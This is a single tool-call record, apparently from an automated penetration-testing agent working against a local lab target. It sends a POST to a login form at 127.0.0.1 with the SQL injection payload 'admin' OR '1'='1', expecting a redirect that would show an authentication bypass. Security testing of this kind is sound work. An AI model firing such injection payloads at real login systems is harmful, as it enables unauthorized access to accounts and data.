# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if response is 302 to /profile indicating auth bypass vs 200 with error message","directly_call_identifier":"sqli_or_1eq1_login","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' OR '1'='1\u0026password=x","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32807/login"}}
```

